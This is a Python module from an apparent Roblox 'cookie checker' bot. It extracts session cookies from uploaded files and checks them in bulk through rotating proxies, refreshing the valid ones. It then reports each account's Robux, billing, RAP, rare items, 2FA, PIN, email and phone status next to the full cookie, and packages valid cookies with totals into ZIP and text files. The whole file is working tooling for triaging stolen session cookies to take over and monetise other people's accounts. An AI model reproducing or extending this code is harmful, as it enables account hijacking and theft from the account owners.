import asyncio
import io
import logging
import re
import zipfile
from pathlib import Path
from typing import Any

import aiohttp

from rob_bot.config import COOKIE_PATTERN, COOKIES_DIR, MAX_CONCURRENT_CHECKS, RESULTS_DIR
from rob_bot.utils.roblox_api import extract_cookies, full_cookie_check, refresh_cookie, validate_cookie

logger = logging.getLogger(__name__)


async def sort_cookies(file_contents: list[str]) -> tuple[list[str], int]:
    all_cookies: set[str] = set()
    for content in file_contents:
        found = extract_cookies(content)
        all_cookies.update(found)
    unique = sorted(all_cookies)
    return unique, len(all_cookies)


async def split_cookies(
    cookies: list[str], chunk_size: int = 100
) -> list[list[str]]:
    return [cookies[i:i + chunk_size] for i in range(0, len(cookies), chunk_size)]


async def validate_cookies_bulk(
    cookies: list[str],
    proxy_getter=None,
    progress_callback=None,
) -> tuple[list[str], list[str]]:
    valid = []
    invalid = []
    sem = asyncio.Semaphore(MAX_CONCURRENT_CHECKS)

    async def _check(cookie: str, idx: int):
        async with sem:
            proxy = None
            if proxy_getter:
                proxy = await proxy_getter()
            async with aiohttp.ClientSession() as session:
                result = await validate_cookie(session, cookie, proxy)
                if result:
                    valid.append(cookie)
                else:
                    invalid.append(cookie)
            if progress_callback:
                await progress_callback(idx + 1, len(cookies), len(valid), len(invalid))

    await asyncio.gather(*[_check(c, i) for i, c in enumerate(cookies)])
    return valid, invalid


async def refresh_cookies_bulk(
    cookies: list[str],
    proxy_getter=None,
    progress_callback=None,
) -> tuple[list[tuple[str, str]], list[str]]:
    refreshed: list[tuple[str, str]] = []
    failed: list[str] = []
    sem = asyncio.Semaphore(MAX_CONCURRENT_CHECKS)

    async def _refresh(cookie: str, idx: int):
        async with sem:
            proxy = None
            if proxy_getter:
                proxy = await proxy_getter()
            async with aiohttp.ClientSession() as session:
                new_cookie = await refresh_cookie(session, cookie, proxy)
                if new_cookie:
                    refreshed.append((cookie, new_cookie))
                else:
                    failed.append(cookie)
            if progress_callback:
                await progress_callback(
                    idx + 1, len(cookies), len(refreshed), len(failed)
                )

    await asyncio.gather(*[_refresh(c, i) for i, c in enumerate(cookies)])
    return refreshed, failed


async def mass_check_cookies(
    cookies: list[str],
    params: dict[str, bool],
    proxy_getter=None,
    progress_callback=None,
) -> tuple[list[dict[str, Any]], list[str]]:
    results: list[dict[str, Any]] = []
    invalid: list[str] = []
    sem = asyncio.Semaphore(MAX_CONCURRENT_CHECKS)

    async def _check(cookie: str, idx: int):
        async with sem:
            proxy = None
            if proxy_getter:
                proxy = await proxy_getter()
            async with aiohttp.ClientSession() as session:
                result = await full_cookie_check(session, cookie, params, proxy)
                if result:
                    result["cookie_full"] = cookie
                    results.append(result)
                else:
                    invalid.append(cookie)
            if progress_callback:
                await progress_callback(
                    idx + 1, len(cookies), len(results), len(invalid)
                )

    await asyncio.gather(*[_check(c, i) for i, c in enumerate(cookies)])
    return results, invalid


def format_check_result(r: dict[str, Any]) -> str:
    lines = []
    lines.append(f"{'='*40}")
    lines.append(f"Username: {r.get('username', '??')}")
    lines.append(f"Display Name: {r.get('display_name', '??')}")
    lines.append(f"User ID: {r.get('user_id', '??')}")
    if r.get("created"):
        lines.append(f"Registered: {r['created']}")
    if r.get("country"):
        lines.append(f"Country: {r['country']}")
    lines.append("")

    if "robux" in r:
        lines.append(f"Robux: R${r['robux']:,}" if r['robux'] else "Robux: R$0")
    if "billing" in r:
        lines.append(f"Billing: R${r['billing']:,}" if r['billing'] else "Billing: R$0")
    if "pending" in r:
        lines.append(f"Pending: R${r['pending']:,}" if r['pending'] else "Pending: R$0")
    if "rap" in r:
        lines.append(f"RAP: R${r['rap']:,}" if r['rap'] else "RAP: R$0")
    if "donate_year" in r:
        lines.append(f"Donated (Year): R${r['donate_year']:,}")
    if "cards" in r:
        lines.append(f"Cards: {r['cards']}")
    lines.append("")

    lines.append(f"Premium: {'Yes' if r.get('premium') else 'No'}")
    lines.append(f"Can Trade: {'Yes' if r.get('can_trade') else 'No'}")
    lines.append(f"Email Set: {'Yes' if r.get('email_set') else 'No'}")
    lines.append(f"Email Verified: {'Yes' if r.get('email_verified') else 'No'}")
    lines.append(f"2FA: {'Yes' if r.get('twofa') else 'No'}")
    lines.append(f"PIN: {'Yes' if r.get('pin') else 'No'}")
    if r.get("phone"):
        lines.append(f"Phone: {r['phone']}")
    if r.get("age_group"):
        lines.append(f"Age Group: {r['age_group']}")
    if r.get("verified_age") is not None:
        lines.append(f"Verified Age: {'Yes' if r['verified_age'] else 'No'}")
    if r.get("verified_voice") is not None:
        lines.append(f"Verified Voice: {'Yes' if r['verified_voice'] else 'No'}")
    lines.append("")

    if r.get("friends") is not None:
        lines.append(f"Friends: {r['friends']}")
    if r.get("followers") is not None:
        lines.append(f"Followers: {r['followers']}")
    if r.get("inventory_privacy"):
        lines.append(f"Inventory Privacy: {r['inventory_privacy']}")
    if r.get("trade_privacy"):
        lines.append(f"Trade Privacy: {r['trade_privacy']}")
    if r.get("sessions_count") is not None:
        lines.append(f"Active Sessions: {r['sessions_count']}")
    lines.append("")

    if r.get("groups_count") is not None:
        lines.append(f"Groups: {r['groups_count']} (Owned: {r.get('groups_owned', 0)})")
    if r.get("groups_funds") is not None:
        lines.append(f"Groups Funds: R${r['groups_funds']:,}")
    if r.get("bundles_count") is not None:
        lines.append(f"Bundles: {r['bundles_count']}")
    lines.append("")

    if r.get("rare_items"):
        lines.append(f"Rare Items: {', '.join(r['rare_items'])}")
    if r.get("gamepasses_count") is not None:
        lines.append(f"Gamepasses: {r['gamepasses_count']}")
    if r.get("badges_count") is not None:
        lines.append(f"Badges: {r['badges_count']}")
    lines.append("")

    lines.append(f"Cookie: {r.get('cookie_full', r.get('cookie_short', '??'))}")
    lines.append(f"{'='*40}")
    return "\n".join(lines)


def create_results_zip(
    results: list[dict[str, Any]], invalid: list[str], check_id: str
) -> Path:
    zip_path = RESULTS_DIR / f"check_{check_id}.zip"
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        valid_text = "\n\n".join(format_check_result(r) for r in results)
        zf.writestr("valid.txt", valid_text)

        cookies_only = "\n".join(r.get("cookie_full", "") for r in results if r.get("cookie_full"))
        zf.writestr("valid_cookies.txt", cookies_only)

        if invalid:
            zf.writestr("invalid.txt", "\n".join(invalid))

        summary = f"Total: {len(results) + len(invalid)}\nValid: {len(results)}\nInvalid: {len(invalid)}\n"
        total_robux = sum(r.get("robux", 0) or 0 for r in results)
        total_rap = sum(r.get("rap", 0) or 0 for r in results)
        summary += f"\nTotal Robux: R${total_robux:,}\nTotal RAP: R${total_rap:,}\n"
        premium_count = sum(1 for r in results if r.get("premium"))
        summary += f"Premium: {premium_count}\n"
        rare_count = sum(1 for r in results if r.get("rare_items"))
        summary += f"With Rare Items: {rare_count}\n"
        zf.writestr("summary.txt", summary)

    with open(zip_path, "wb") as f:
        f.write(buf.getvalue())
    return zip_path


def create_results_txt(
    results: list[dict[str, Any]], invalid: list[str], check_id: str
) -> Path:
    txt_path = RESULTS_DIR / f"check_{check_id}.txt"
    lines = []
    lines.append(f"=== Cookie Check Results ===")
    lines.append(f"Total: {len(results) + len(invalid)} | Valid: {len(results)} | Invalid: {len(invalid)}")
    total_robux = sum(r.get("robux", 0) or 0 for r in results)
    total_rap = sum(r.get("rap", 0) or 0 for r in results)
    lines.append(f"Total Robux: R${total_robux:,} | Total RAP: R${total_rap:,}")
    lines.append("")
    for r in results:
        lines.append(format_check_result(r))
        lines.append("")
    if invalid:
        lines.append("=== Invalid Cookies ===")
        for c in invalid:
            lines.append(c)
    with open(txt_path, "w") as f:
        f.write("\n".join(lines))
    return txt_path
